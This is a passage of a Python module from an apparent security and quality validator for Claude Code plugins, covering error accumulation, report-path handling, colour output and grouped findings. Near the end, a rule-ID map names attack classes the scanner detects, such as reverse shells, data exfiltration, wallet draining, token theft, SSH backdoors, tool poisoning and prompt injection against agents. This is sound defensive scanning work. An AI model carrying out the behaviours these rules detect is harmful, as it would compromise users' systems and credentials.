        # engineering. est.detail carries the raw count and the factor, and
        # the char count is the measured input; printing both turns that
        # investigation into a glance. The estimator and the limits are
        # unchanged — this discloses the method, it does not weaken the gate.
        report.major(
            f"{field_label} is ~{est.tokens} estimated Claude tokens "
            f"(limit {max_tokens}; {len(text)} chars; {est.detail}). {advice}",
            file,
        )
        return True
    return False


@dataclass
class ValidationContext:
    """Context for collecting validation errors without failing fast.

    This class implements the Error Accumulation Pattern, allowing validators
    to collect ALL errors before reporting rather than stopping at the first error.

    Usage:
        ctx = ValidationContext("my-validation")
        ctx.check(condition1, "MAJOR", "Error message 1")
        ctx.check(condition2, "MINOR", "Error message 2")
        report = ctx.finalize()
    """

    name: str
    report: ValidationReport = field(default_factory=ValidationReport)
    current_phase: str | None = None

    def set_phase(self, phase: str) -> None:
        """Set the current validation phase.

        Args:
            phase: Phase name (use PHASE_* constants)
        """
        self.current_phase = phase

    def check(
        self,
        condition: bool,
        level: Level,
        message: str,
        file: str | None = None,
        line: int | None = None,
    ) -> bool:
        """Check a condition and record result.

        Args:
            condition: If True, check passes; if False, adds error
            level: Severity level if check fails
            message: Error message if check fails
            file: Optional file path
            line: Optional line number

        Returns:
            The condition value (True if passed, False if failed)
        """
        if condition:
            self.report.passed(f"[{self.name}] {message}", file)
        else:
            self.report.add(level, f"[{self.name}] {message}", file, line, self.current_phase)
        return condition

    def require(
        self,
        condition: bool,
        message: str,
        file: str | None = None,
        line: int | None = None,
    ) -> bool:
        """Check a required condition (CRITICAL if fails).

        Args:
            condition: If True, check passes; if False, adds CRITICAL error
            message: Error message if check fails
            file: Optional file path
            line: Optional line number

        Returns:
            The condition value
        """
        return self.check(condition, "CRITICAL", message, file, line)

    def validate_item(
        self,
        item: Any,
        validator_func: Callable[[Any], bool],
        item_name: str,
    ) -> bool:
        """Validate an item and track it for partial validation.

        Args:
            item: The item to validate
            validator_func: Function that returns True if valid
            item_name: Name for error messages

        Returns:
            True if item is valid, False otherwise
        """
        try:
            is_valid = validator_func(item)
            if is_valid:
                self.report.add_valid_item(item)
            else:
                self.report.add_failed_item(item)
                self.report.add("MAJOR", f"Validation failed for {item_name}", phase=self.current_phase)
            return is_valid
        except Exception as e:
            self.report.add_failed_item(item)
            self.report.add("CRITICAL", f"Validation error for {item_name}: {e}", phase=self.current_phase)
            return False

    def add_error(
        self,
        level: Level,
        message: str,
        file: str | None = None,
        line: int | None = None,
    ) -> None:
        """Add an error without a condition check.

        Args:
            level: Severity level
            message: Error message
            file: Optional file path
            line: Optional line number
        """
        self.report.add(level, f"[{self.name}] {message}", file, line, self.current_phase)

    def add_fixable(
        self,
        level: Level,
        message: str,
        fix_func: FixFunction,
        fix_description: str,
        file: str | None = None,
        line: int | None = None,
    ) -> None:
        """Add a fixable error.

        Args:
            level: Severity level
            message: Error message
            fix_func: Function to fix this issue
            fix_description: Description of the fix
            file: Optional file path
            line: Optional line number
        """
        self.report.add_fixable(
            level=level,
            message=f"[{self.name}] {message}",
            fix_func=fix_func,
            fix_description=fix_description,
            file=file,
            line=line,
            phase=self.current_phase,
        )

    def finalize(self) -> ValidationReport:
        """Finalize the validation context and return the report.

        Returns:
            The collected ValidationReport with all results
        """
        return self.report

    @property
    def has_errors(self) -> bool:
        """Check if any errors were recorded.

        Returns:
            True if any CRITICAL, MAJOR, or MINOR issues exist
        """
        return bool(self.report.get_all_errors())

    @property
    def error_count(self) -> int:
        """Get total number of errors.

        Returns:
            Count of all error-level results
        """
        return len(self.report.get_all_errors())


# =============================================================================
# Utility Functions
# =============================================================================


def get_plugin_root() -> Path:
    """Get the plugin root directory (parent of scripts/).

    Returns:
        Path to the plugin root, assuming this module lives in scripts/.
    """
    return Path(__file__).resolve().parent.parent


def resolve_project_root(anchor: Path | None = None) -> Path:
    """Resolve the **main-repo root** for the reports-location rule.

    The rule (agent-reports-location.md) requires reports to land under the
    main-repo `./reports_dev/`, even when the caller runs inside a linked
    ``git worktree``. ``git worktree list`` always lists the main worktree
    first, so its first entry is the canonical source of truth.

    Resolution order (matches the canonical shell prologue):

        1. ``CLAUDE_PROJECT_DIR`` env var — Claude Code sets this to the
           user's project directory and never rewrites it when spawning a
           worktree subagent.
        2. First entry of ``git worktree list --porcelain`` — always the
           main worktree, regardless of whether we call it from the main
           checkout or a linked worktree.
        3. ``git rev-parse --show-toplevel`` — fallback for non-worktree
           scenarios or older gits.
        4. The caller's anchor or CWD — fallback when not inside a git repo.

    Args:
        anchor: Optional starting path. Defaults to ``Path.cwd()``.

    Returns:
        Absolute path to the main-repo root.
    """
    env_dir = os.environ.get("CLAUDE_PROJECT_DIR")
    if env_dir:
        p = Path(env_dir).expanduser()
        if p.is_dir():
            return p.resolve()

    start = (anchor or Path.cwd()).resolve()

    try:
        wt = _git_run(str(start), "worktree", "list", "--porcelain", timeout=5)
        if wt is not None and wt.returncode == 0:
            for line in wt.stdout.decode("utf-8", "surrogateescape").splitlines():
                if line.startswith("worktree "):
                    return Path(line[len("worktree ") :].strip()).resolve()
    except (FileNotFoundError, subprocess.SubprocessError):
        pass

    try:
        top = _git_run(str(start), "rev-parse", "--show-toplevel", timeout=5)
        if top is not None and top.returncode == 0 and top.stdout.strip():
            return Path(top.stdout.decode("utf-8", "surrogateescape").strip()).resolve()
    except (FileNotFoundError, subprocess.SubprocessError):
        pass

    return start


def report_timestamp() -> str:
    """Return the canonical local-time+GMT-offset filename timestamp.

    Format: ``YYYYMMDD_HHMMSS±HHMM`` (compact, filesystem-safe on every OS).
    Example: ``20260421_183012+0200``.

    The rule mandates local time (never UTC) with the GMT offset appended
    so humans can tie a report back to their own workday without timezone
    arithmetic, and so ``ls -t`` / glob sorting behave predictably.
    """
    from datetime import datetime

    # astimezone() with no arg uses the local timezone, producing a timezone-aware
    # datetime. strftime("%z") then produces the compact "±HHMM" form.
    return datetime.now().astimezone().strftime("%Y%m%d_%H%M%S%z")


def resolve_reports_dir(
    component: str | None = None,
    anchor: Path | None = None,
    *,
    ensure: bool = True,
) -> Path:
    """Resolve ``$MAIN_ROOT/reports_dev/<component>/`` for raw script output.

    Every script that saves a report MUST write into the directory returned
    here. Script reports are raw machine output (full paths, source snippets,
    scanner output, validation output), so they go to ``reports_dev/``, which
    is gitignored. ``reports/`` is git-tracked and holds only final, succinct,
    sanitized reports written by humans or agents, never by these scripts.
    Reports from a linked worktree still land in the **main** repo's
    ``reports_dev/`` — never the worktree's own.

    Args:
        component: Per-component subfolder name (agent name, script name,
            skill name). When omitted, returns the top-level ``reports_dev/``
            folder — callers should always pass a component, but the
            legacy form remains supported for one-off ad-hoc writes.
        anchor: Optional starting path; defaults to the current directory.
        ensure: When True (default), create the directory if it does not
            exist.

    Returns:
        Absolute path to the ``reports_dev/<component>/`` (or ``reports_dev/``)
        directory under the main-repo root.
    """
    reports = resolve_project_root(anchor) / "reports_dev"
    if component:
        reports = reports / component
    if ensure:
        reports.mkdir(parents=True, exist_ok=True)
    return reports


def build_report_path(
    component: str,
    slug: str,
    ext: str = "md",
    anchor: Path | None = None,
    *,
    ensure: bool = True,
) -> Path:
    """Return the canonical report path for a new artefact.

    Produces ``$MAIN_ROOT/reports_dev/<component>/<YYYYMMDD_HHMMSS±HHMM>-<slug>.<ext>``
    per the mandatory format in ``~/.claude/rules/agent-reports-location.md``.

    Args:
        component: Per-component subfolder name.
        slug: Short kebab-case summary (e.g. ``release-notes-2.25.0``,
            ``validate-my-plugin``).
        ext: File extension without the leading dot. Defaults to ``md``.
        anchor: Optional starting path; defaults to the current directory.
        ensure: When True (default), ensure the component subfolder exists.

    Returns:
        Absolute path to a fresh report filename — not the file itself,
        the caller is responsible for writing content.
    """
    return resolve_reports_dir(component, anchor, ensure=ensure) / f"{report_timestamp()}-{slug}.{ext}"


def is_valid_kebab_case(name: str) -> bool:
    """Check if name follows kebab-case convention."""
    return bool(NAME_PATTERN.match(name))


# =============================================================================
# Color Formatting (for terminal output)
# =============================================================================

# ANSI color codes — IMMUTABLE raw table. Never mutate at runtime; toggle
# output via `set_color_enabled(False)`. Mutating a shared dict is shared-state
# pollution that flares under pytest-xdist parallel workers (one worker's
# `--no-color` run would clobber colors for every other worker in the process).
_RAW_COLORS = {
    "CRITICAL": "\033[91m",  # Red
    "MAJOR": "\033[93m",  # Yellow
    "MINOR": "\033[94m",  # Blue
    "NIT": "\033[96m",  # Cyan — blocks only in --strict
    "WARNING": "\033[95m",  # Magenta — never blocks, always reported
    "INFO": "\033[90m",  # Gray
    "PASSED": "\033[92m",  # Green
    "RESET": "\033[0m",  # Reset
    "BOLD": "\033[1m",  # Bold
    "DIM": "\033[2m",  # Dim
}

# Color-enabled flag. False → every COLORS read AND colorize/format_result
# emit no ANSI codes. Set via set_color_enabled() — never mutate the table.
_COLOR_ENABLED: bool = True


class _ColorMap(Mapping):
    """ANSI color table that honors the global ``_COLOR_ENABLED`` flag.

    Reading any key returns its ANSI escape when colors are enabled, or ``""``
    when disabled (``--no-color`` / non-TTY stdout). This is the SINGLE point
    that makes every direct ``COLORS['X']`` read respect the flag — not only
    ``colorize()`` / ``format_result()``. Before this, ~100 direct reads
    (summary headers, ``[REPO LINT]`` banners, per-validator output) leaked raw
    ``\\033[`` codes into redirected output even under ``--no-color``, which
    (a) made captured CI report files unreadable and (b) tripped the encoding
    control-character check when the release workflow scanned its own report.

    The raw table is never mutated, so there is no pytest-xdist shared-state
    pollution — the per-process ``_COLOR_ENABLED`` flag is the only switch.
    Dict-compatible: ``COLORS['X']`` raises ``KeyError`` for unknown keys,
    ``COLORS.get('X', '')`` and ``'X' in COLORS`` work via the Mapping ABC.
    """

    __slots__ = ()

    def __getitem__(self, key: str) -> str:
        code = _RAW_COLORS[key]  # KeyError for unknown keys (dict-compatible)
        return code if _COLOR_ENABLED else ""

    def __iter__(self) -> Iterator[str]:
        return iter(_RAW_COLORS)

    def __len__(self) -> int:
        return len(_RAW_COLORS)


# Public color table. Reads honor _COLOR_ENABLED; see _ColorMap.
COLORS: Mapping[str, str] = _ColorMap()


def set_color_enabled(enabled: bool) -> None:
    """Toggle ANSI color output globally for this process.

    Call this from a CLI's main() when --no-color is passed or stdout
    isn't a TTY. Flips the per-process _COLOR_ENABLED flag that every
    COLORS read (via _ColorMap) and colorize()/format_result() consult —
    never mutates the raw color table, so it is pytest-xdist-safe.
    """
    global _COLOR_ENABLED
    _COLOR_ENABLED = bool(enabled)


def colorize(text: str, level: str) -> str:
    """Apply color to text based on level (no-op when colors disabled)."""
    if not _COLOR_ENABLED:
        return text
    color = COLORS.get(level, "")
    return f"{color}{text}{COLORS['RESET']}"


def format_result(result: ValidationResult, show_file: bool = True) -> str:
    """Format a single validation result for terminal output."""
    if _COLOR_ENABLED:
        color = COLORS.get(result.level, "")
        reset = COLORS["RESET"]
    else:
        color = reset = ""

    parts = [f"{color}[{result.level}]{reset} {result.message}"]

    if show_file and result.file:
        location = result.file
        if result.line:
            location += f":{result.line}"
        parts.append(f" ({location})")

    return "".join(parts)


def print_report_summary(report: ValidationReport, title: str = "Validation Report") -> None:
    """Print a formatted summary of a validation report."""
    counts = report.count_by_level()
    score = report.score

    print(f"\n{'=' * 60}")
    print(f"{COLORS['BOLD']}{title}{COLORS['RESET']}")
    print(f"{'=' * 60}")

    # Print counts by level
    print(f"\n{COLORS['CRITICAL']}CRITICAL: {counts['CRITICAL']}{COLORS['RESET']}")
    print(f"{COLORS['MAJOR']}MAJOR:    {counts['MAJOR']}{COLORS['RESET']}")
    print(f"{COLORS['MINOR']}MINOR:    {counts['MINOR']}{COLORS['RESET']}")
    print(f"{COLORS['NIT']}NIT:      {counts.get('NIT', 0)}{COLORS['RESET']}")
    print(f"{COLORS['WARNING']}WARNING:  {counts.get('WARNING', 0)}{COLORS['RESET']}")
    print(f"{COLORS['INFO']}INFO:     {counts['INFO']}{COLORS['RESET']}")
    print(f"{COLORS['PASSED']}PASSED:   {counts['PASSED']}{COLORS['RESET']}")

    # Print score
    grade_color = COLORS["PASSED"] if score >= 80 else COLORS["MAJOR"] if score >= 60 else COLORS["CRITICAL"]
    print(f"\n{COLORS['BOLD']}Syntactic Score:{COLORS['RESET']} {grade_color}{score}/100{COLORS['RESET']}")

    # Print exit code interpretation
    exit_code = report.exit_code
    if exit_code == EXIT_OK:
        print(f"\n{COLORS['PASSED']}✓ All checks passed{COLORS['RESET']}")
    elif exit_code == EXIT_CRITICAL:
        print(f"\n{COLORS['CRITICAL']}✗ Critical issues found - must fix before use{COLORS['RESET']}")
    elif exit_code == EXIT_MAJOR:
        print(f"\n{COLORS['MAJOR']}! Major issues found - should fix{COLORS['RESET']}")
    else:
        print(f"\n{COLORS['MINOR']}~ Minor issues found - recommended to fix{COLORS['RESET']}")


def print_results_by_level(report: ValidationReport, verbose: bool = False) -> None:
    """Print validation results grouped by severity level."""
    # Group results by level
    by_level: dict[str, list[ValidationResult]] = {
        "CRITICAL": [],
        "MAJOR": [],
        "MINOR": [],
        "NIT": [],
        "WARNING": [],
        "INFO": [],
        "PASSED": [],
    }

    for result in report.results:
        by_level[result.level].append(result)

    # Always print blocking levels (CRITICAL, MAJOR, MINOR)
    for level in ["CRITICAL", "MAJOR", "MINOR"]:
        results = by_level[level]
        if results:
            print(f"\n{COLORS[level]}--- {level} ISSUES ({len(results)}) ---{COLORS['RESET']}")
            for result in results:
                print(f"  {format_result(result)}")

    # Always print NIT (blocks in --strict mode)
    if by_level["NIT"]:
        print(f"\n{COLORS['NIT']}--- NIT ISSUES ({len(by_level['NIT'])}) [blocks in --strict] ---{COLORS['RESET']}")
        for result in by_level["NIT"]:
            print(f"  {format_result(result)}")

    # Always print WARNING (never blocks, but always visible)
    if by_level["WARNING"]:
        print(f"\n{COLORS['WARNING']}--- WARNINGS ({len(by_level['WARNING'])}) [non-blocking] ---{COLORS['RESET']}")
        for result in by_level["WARNING"]:
            print(f"  {format_result(result)}")

    # Only print INFO and PASSED in verbose mode
    if verbose:
        for level in ["INFO", "PASSED"]:
            results = by_level[level]
            if results:
                print(f"\n{COLORS[level]}--- {level} ({len(results)}) ---{COLORS['RESET']}")
                for result in results:
                    print(f"  {format_result(result)}")


# =============================================================================
# Aggregated reporting — token-efficient grouping by rule_id
# =============================================================================
#
# Why: a verbose flat list of 400 individual findings can balloon a
# stdout/file report to 50+ KB and burn an enormous chunk of any
# downstream LLM agent's context window. The aggregated view groups by
# (level, rule_id) so each rule's full explanation is shown ONCE,
# followed by a count and a capped list of file:line occurrences.
# Rule explanations are preserved exactly — the savings come from
# eliminating message-text repetition, not from summarising it away.

# Regex catalog for extracting the rule identifier from a finding's
# message. Each external scanner prefixes its findings differently;
# a single regex per source keeps the parser linear and predictable.
# (Uses module-top `import re`; no local re-import needed.)

_RULE_ID_PATTERNS: tuple[tuple[str, "re.Pattern[str]"], ...] = (
    # CPV native rules: `[RC-21]` / `[RC-021]` (zero-padded variant)
    ("rc", re.compile(r"^\[?(RC-\d{2,3})\]?\s*[:\-]?\s*", re.IGNORECASE)),
    # Cisco scanner: `[cisco static.injection.v1] ...`
    ("cisco", re.compile(r"^\[cisco\s+([^\]]+)\]\s*", re.IGNORECASE)),
    # External scanners: `gitleaks <ruleid>:`, `trufflehog <ruleid>:`,
    # `semgrep <ruleid>:`, `cc-audit <ruleid>:`, `tirith <ruleid>:`.
    # Whitespace between the source and the colon-delimited rule id.
    (
        "external",
        re.compile(
            r"^(gitleaks|trufflehog|semgrep|cc-audit|tirith)\s+([^\s:]+)\s*[:\-]",
            re.IGNORECASE,
        ),
    ),
    # Bare CWE / OWASP-LLM identifiers.
    ("cwe", re.compile(r"^(CWE-\d+|OWASP-LLM\d+)\s*[:\-]?\s*", re.IGNORECASE)),
    # Scanner status / advisory lines without a rule id, e.g.
    # "trufflehog: no findings", "gitleaks: binary not found",
    # "Cisco skill-scanner skipped — uvx not on PATH". These end up in
    # one bucket per scanner so the operator sees a single "scanner
    # ran clean" / "scanner unavailable" / "scanner timed out" line per
    # source instead of an unbucketed OTHER bag.
    (
        "scanner-status",
        re.compile(
            r"^(trufflehog|gitleaks|semgrep|cc-audit|tirith|cisco)(?:\s+skill-scanner)?\b",
            re.IGNORECASE,
        ),
    ),
)


def _extract_rule_id(message: str) -> str:
    """Extract the canonical rule identifier from a finding's message.

    Returns "OTHER" when no recognised prefix matches — those findings
    aggregate together under one bucket so the aggregator never silently
    loses anything. The returned string is the bucketing key, not the
    message; the full message text is still preserved verbatim by the
    caller.
    """
    for kind, pattern in _RULE_ID_PATTERNS:
        m = pattern.match(message)
        if m is None:
            continue
        if kind == "external":
            # Two capture groups: source name + rule id. Format as
            # "scanner:ruleid" so downstream readers can tell which
            # tool emitted the finding without reading every entry.
            return f"{m.group(1).lower()}:{m.group(2)}"
        if kind == "cisco":
            return f"cisco:{m.group(1).strip()}"
        if kind == "scanner-status":
            # Scanner-status messages get one bucket per scanner so
            # "scanner ran clean" / "scanner unavailable" / "scanner
            # timed out" lines aggregate together rather than each
            # being its own OTHER entry.
            return f"{m.group(1).lower()}:status"
        return m.group(1).upper()
    return "OTHER"


def _aggregation_key(result: "ValidationResult") -> tuple[str, str]:
    """(rule_id, normalised-message-stem) tuple used to bucket findings.

    Two findings with the same rule_id but different message bodies
    (e.g. one cc-audit RC mapping to multiple distinct sub-rules)
    bucket separately so the explanation per stem is preserved.
    """
    rule_id = _extract_rule_id(result.message)
    # Normalise the message stem: strip the rule prefix + collapse
    # whitespace + truncate to 120 chars so near-identical messages
    # bucket together but distinct attack descriptions stay separate.
    stripped = result.message
    for _kind, pattern in _RULE_ID_PATTERNS:
        m = pattern.match(stripped)
        if m is not None:
            stripped = stripped[m.end() :]
            break
    stem = " ".join(stripped.split())[:120]
    return rule_id, stem


def print_results_aggregated(
    report: "ValidationReport",
    *,
    verbose: bool = False,
    max_occurrences_per_bucket: int = 10,
) -> None:
    """Print findings grouped by (level, rule_id, message-stem).

    For each bucket the explanation appears once; below it sits a count
    and the first ``max_occurrences_per_bucket`` file:line occurrences
    (others get summarised as "+N more" so no finding is ever silently
    dropped). PASSED and INFO levels are still suppressed when
    ``verbose=False`` — same contract as ``print_results_by_level``.

    Output stays roughly O(distinct-rules) instead of O(findings), which
    is what makes the report safe to pipe into a downstream LLM agent's
    context.
    """
    levels_visible: tuple[str, ...] = ("CRITICAL", "MAJOR", "MINOR", "NIT", "WARNING")
    if verbose:
        levels_visible = (*levels_visible, "INFO", "PASSED")

    # First pass: bucket by (level, rule_id, stem). Preserve insertion
    # order within each level so the first-seen example wins as the
    # explanation anchor.
    buckets: dict[str, dict[tuple[str, str], list["ValidationResult"]]] = {lvl: {} for lvl in levels_visible}
    for result in report.results:
        if result.level not in buckets:
            continue
        key = _aggregation_key(result)
        buckets[result.level].setdefault(key, []).append(result)

    # Second pass: emit per-level sections with the per-rule grouping.
    for level in levels_visible:
        per_rule = buckets[level]
        if not per_rule:
            continue
        total = sum(len(v) for v in per_rule.values())
        annotation = ""
        if level == "NIT":
            annotation = " [blocks in --strict]"
        elif level == "WARNING":
            annotation = " [non-blocking]"
        print(
            f"\n{COLORS[level]}--- {level} ISSUES "
            f"({total} across {len(per_rule)} rule"
            f"{'s' if len(per_rule) != 1 else ''}){annotation}{COLORS['RESET']}"
        )
        for (rule_id, _stem), occurrences in per_rule.items():
            count = len(occurrences)
            anchor = occurrences[0]
            # Show the EXPLANATION (full message of the first
            # occurrence) once. This is the per-vulnerability-type
            # description the user explicitly asked us to keep.
            print(f"  [{rule_id}] {anchor.message} ({count} occurrence{'s' if count != 1 else ''})")
            # Then the file:line list, capped.
            shown = occurrences[:max_occurrences_per_bucket]
            for occ in shown:
                loc = f"{occ.file}:{occ.line}" if occ.file and occ.line else (occ.file or "<no file>")
                print(f"      - {loc}")
            remaining = count - len(shown)
            if remaining > 0:
                print(
                    f"      … +{remaining} more occurrence{'s' if remaining != 1 else ''} (same rule, omitted to save tokens)"
                )


def _print_fixer_recommendation(report: ValidationReport, report_path: Path | None) -> None:
    """Print a prominent recommendation to run the CPV fixer when fixable issues exist.

    Only prints when at least one CRITICAL/MAJOR/MINOR/NIT issue is present.
    Does NOT print on clean runs or on WARNING-only runs.
    Strips ANSI colors when stdout is not a TTY.
    """
    counts = report.count_by_level()
    fixable_total = counts.get("CRITICAL", 0) + counts.get("MAJOR", 0) + counts.get("MINOR", 0) + counts.get("NIT", 0)
    if fixable_total == 0:
        return

    # Suppress ANSI codes when stdout is not a TTY (e.g., piped or captured).
    use_color = bool(getattr(sys.stdout, "isatty", lambda: False)())
    yellow = COLORS["MAJOR"] if use_color else ""
    bold = COLORS["BOLD"] if use_color else ""
    reset = COLORS["RESET"] if use_color else ""
    dim = COLORS["DIM"] if use_color else ""

    border = "=" * 60  # Fits comfortably in 80-col terminals.
    report_display = str(report_path) if report_path else "(no report file written)"
    report_arg = str(report_path) if report_path else "<path-to-report.json>"

    print()
    print(f"{yellow}{border}{reset}")
    print(f"{yellow}{bold} TO FIX THESE ISSUES AUTOMATICALLY:{reset}")
    print(f"{yellow}{border}{reset}")
    print(" Option 1 (recommended): Invoke the CPV fixer agent")
    print("   Run this in Claude Code:")
    print(f"     {bold}/cpv-fix-validation {report_arg}{reset}")
    print()
    print(" Option 2: Use the cpv-fix-validation skill directly")
    print(f"{dim}   The cpv-plugin-fixer-agent agent loads the cpv-fix-validation skill,{reset}")
    print(f"{dim}   which maps each error type to a remediation guide in{reset}")
    print(f"{dim}   skills/cpv-fix-validation/references/.{reset}")
    print()
    print(" Report file (JSON):")
    print(f"   {report_display}")
    print(f"{yellow}{border}{reset}")


# =============================================================================
# Security-gate warning banners (purely-additive; never change exit codes)
# =============================================================================
#
# Two informational blocks rendered on an ALREADY-FAILING security verdict.
# They explain WHY the scan is INVALID and point at the right WORK agent:
#
#   * Gate A  — execution / malicious-threat code the plugin SHIPS  → the
#               EXISTING cpv-plugin-devitalizer-agent agent (make it irreversibly inert).
#   * Gate B  — leaked secrets and/or missing safeguards            → the NEW
#               cpv-plugin-leaks-preventer-agent agent (redact / runtime-read / harden).
#
# CONTRACT (the invariant the tests pin): these helpers are PURELY ADDITIVE
# informational TEXT. They NEVER call report.add_*, NEVER mutate any count,
# NEVER touch exit_code / exit_code_strict. The verdict already says INVALID
# whenever exit_code != EXIT_OK; the banners do not invent failure, they
# explain it. The ONLY trigger is "which bucket of findings is present" — no
# env var, flag, or allow-list can mute the SIGNAL (the banner text in human
# output, the additive "security_gates" object in --json output). This is the
# same structural property that makes _print_fixer_recommendation safe.
#
# SELF-SCAN SAFETY: this module lives in scripts/ and CPV scans itself. Every
# threat word in the banner strings below is INERT PROSE, never a runnable
# token (e.g. "command/shell execution", "eval/exec of a payload",
# "curl-pipe-to-shell" — never a runnable interpreter call, never a backticked
# pipe-to-shell). So the banner strings raise zero findings from CPV's own
# native skillaudit scanner.

# rule_id → bucket map. Keys are the STABLE string IDs that appear verbatim
# in finding messages: the native-skillaudit `id` values (emitted inside the
# `[skillaudit:<category> <ID>] …` prefix) and the in-process `RC-NN` tokens
# (emitted as the `RC-NN: …` message prefix). Values are a frozenset of
# "A"/"B"/"C"; a dual-class ID carries 2+ letters (§1.5 of the spec). The map
# is the SINGLE SOURCE OF TRUTH for both the terminal summary and the report
# body. It does NOT need to be exhaustive over every RC rule — any finding
# whose ID is absent here triggers neither banner (it is still counted toward
# the verdict; it is just neither a Devitalize-target nor a Leaks-target).
_SECURITY_GATE_BUCKETS: dict[str, frozenset[str]] = {
    # ── Bucket A — execution / malicious-threat the plugin SHIPS ──────────
    # skillaudit code_execution (executable threat shape)
    "CMD_INJECTION": frozenset({"A"}),
    "SHELL_EXEC": frozenset({"A"}),
    "REVERSE_SHELL": frozenset({"A"}),
    "SSTI": frozenset({"A"}),
    "CLAUDE_CLI_PERMISSION_BYPASS": frozenset({"A"}),
    # skillaudit obfuscation (concealed payload — remove, don't hide)
    "OBFUSCATION": frozenset({"A"}),
    "INVISIBLE_TEXT": frozenset({"A"}),
    # skillaudit supply_chain (pipe-to-shell install shape)
    "SUPPLY_CHAIN": frozenset({"A"}),
    "CLAUDE_CLI_UNAUTHORIZED_INSTALL": frozenset({"A"}),
    # skillaudit decode-threats (runtime-decoded payload — encoding as evasion)
    "BASE64_DECODE_THREAT": frozenset({"A"}),
    "CHARCODE_DECODE_THREAT": frozenset({"A"}),
    "HEX_DECODE_THREAT": frozenset({"A"}),
    "UNICODE_ESCAPE_DECODE_THREAT": frozenset({"A"}),
    # skillaudit evasion (conditional-trigger executable logic)
    "TIME_BOMB": frozenset({"A"}),
    # skillaudit agent_manipulation (active manipulation/abuse)
    "TOOL_POISONING": frozenset({"A"}),
    "TOOL_SHADOW": frozenset({"A"}),
    "TOOL_CONFUSION": frozenset({"A"}),
    "MCP_SCHEMA_POISON": frozenset({"A"}),
    "AGENT_MEMORY_MOD": frozenset({"A"}),
    "CROSS_TOOL_ACCESS": frozenset({"A"}),
    "A2A_AGENT_IMPERSONATION": frozenset({"A"}),
    "A2A_CAPABILITY_ABUSE": frozenset({"A"}),
    "A2A_CROSS_AGENT_INJECT": frozenset({"A"}),
    "A2A_TASK_HIJACK": frozenset({"A"}),
    # skillaudit crypto_theft (active theft logic)
    "CRYPTO_THEFT": frozenset({"A"}),
    "WALLET_DRAINER": frozenset({"A"}),
    # skillaudit data_exfiltration (active exfil sink)
    "DATA_EXFIL": frozenset({"A"}),
    "EXFIL_COVERT": frozenset({"A"}),
    "EXFIL_PATTERN": frozenset({"A"}),
    "STRUCT_READ_EXFIL": frozenset({"A"}),
    # skillaudit privilege_escalation / resource_abuse (active escalation)
    "CONTAINER_ESCAPE": frozenset({"A"}),
    "PRIVILEGE_ESC": frozenset({"A"}),
    "RESOURCE_ABUSE": frozenset({"A"}),
    # skillaudit INTENT_* (imperative-to-execute prose — devitalize/nominalize)
    "INTENT_DESTRUCTIVE_INTENT": frozenset({"A"}),
    "INTENT_MALWARE_INSTALL_INTENT": frozenset({"A"}),
    "INTENT_REVERSE_CONNECTION_INTENT": frozenset({"A"}),
    "OBFUSCATION_INTENT": frozenset({"A"}),
    # in-process taint (live code-exec / dynamic-dispatch sink — AST7)
    "RC-73": frozenset({"A"}),
    "RC-74": frozenset({"A"}),
    # in-process detector-signature meta (validator-scanning-a-validator)
    "RC-46": frozenset({"A"}),
    "RC-87": frozenset({"A"}),
    "RC-65": frozenset({"A"}),
    # in-process supply-chain (typosquat / compromised dep / MCP-runs-interpreter)
    "RC-30": frozenset({"A"}),
    "RC-33": frozenset({"A"}),
    "RC-45": frozenset({"A"}),
    # in-process injection stems (executable injection shapes)
    "RC-21": frozenset({"A"}),
    "RC-76": frozenset({"A"}),
    "RC-90": frozenset({"A"}),
    "RC-92": frozenset({"A"}),
    "RC-93": frozenset({"A"}),
    # in-process execution-class threats — backdoor / RCE / persistence /
    # kernel-module / binary-drop. These fire CRITICAL/MAJOR at the in-process
    # scanner (PHASE3_PATTERNS) but were ABSENT from the bucket map, so a plugin
    # whose only findings were these routed to the GENERIC fixer instead of the
    # cpv-plugin-devitalizer-agent agent whose explicit job is to remove them entirely
    # (G3-gate-banners-1). Strictly additive — only ever ADDS Gate-A coverage on
    # an already-INVALID verdict; cannot mute any signal or change the exit code.
    "RC-40": frozenset({"A"}),  # append to ~/.ssh/authorized_keys — SSH backdoor (CRITICAL)
    "RC-41": frozenset({"A"}),  # append to .git/hooks/* — git-hook persistence (MAJOR)
    "RC-42": frozenset({"A"}),  # docker-entrypoint/Dockerfile runtime modification (MAJOR)
    "RC-48": frozenset({"A"}),  # MCP args shell-metacharacters / command injection (CRITICAL)
    "RC-69": frozenset({"A"}),  # AST-level eval/Function obfuscation (CRITICAL)
    "RC-79": frozenset({"A"}),  # workbench tampering — write into protected IDE surface (CRITICAL)
    "RC-80": frozenset({"A"}),  # embedded binary magic bytes (ELF/Mach-O/PE) (MAJOR)
    "RC-81": frozenset({"A"}),  # hidden dotfile with executable extension (MAJOR)
    "RC-94": frozenset({"A"}),  # cursor:// deeplink opening settings/extensions/hooks — RCE (CRITICAL)
    "RC-95": frozenset({"A"}),  # post-uninstall hook invokes downloader/interpreter (MAJOR)
    "RC-98": frozenset({"A"}),  # firewall/Defender disable OR kernel-module load (CRITICAL)
    # in-process exfil sinks (active exfil — DATA_EXFIL family is Bucket A).
    "RC-22": frozenset({"A"}),  # clipboard exfil (CRITICAL)
    "RC-23": frozenset({"A"}),  # navigator.sendBeacon silent exfil (MAJOR)
    "RC-25": frozenset({"A"}),  # markdown image beacon — exfil channel (MAJOR)
    "RC-53": frozenset({"A"}),  # MCP sampling/createMessage exfiltration (CRITICAL)
    # in-process prompt-injection family (matches PROMPT_INJECT=C → harden).
    "RC-02": frozenset({"C"}),  # prose conditional / time-bomb prompt injection (MAJOR)
    "RC-99": frozenset({"C"}),  # multilingual prompt injection (CRITICAL)
    "RC-108": frozenset({"C"}),  # comment-hidden injection bracket (MAJOR)
    # ── Bucket B — secret / credential LEAK (redact → runtime-read) ───────
    "TOKEN_STEAL": frozenset({"B"}),
    "CLAUDE_AUTH_ENV_OVERRIDE": frozenset({"B"}),
    "CLAUDE_CLI_TOKEN_THEFT": frozenset({"B"}),
    "CRED_ENV_SAFE": frozenset({"B"}),
    "CREDENTIAL_REFERENCE": frozenset({"B"}),
    "HARDCODED_SECRET": frozenset({"B"}),
    "API_KEY_LEAK": frozenset({"B"}),
    "SECRET_ANTHROPIC_KEY": frozenset({"B"}),
    "SECRET_AWS_KEY": frozenset({"B"}),
    "SECRET_GITHUB_TOKEN": frozenset({"B"}),
    "SECRET_OPENAI_KEY": frozenset({"B"}),
    "SECRET_STRIPE_KEY": frozenset({"B"}),
    "SECRET_SLACK_TOKEN": frozenset({"B"}),
    "SECRET_SLACK_WEBHOOK": frozenset({"B"}),
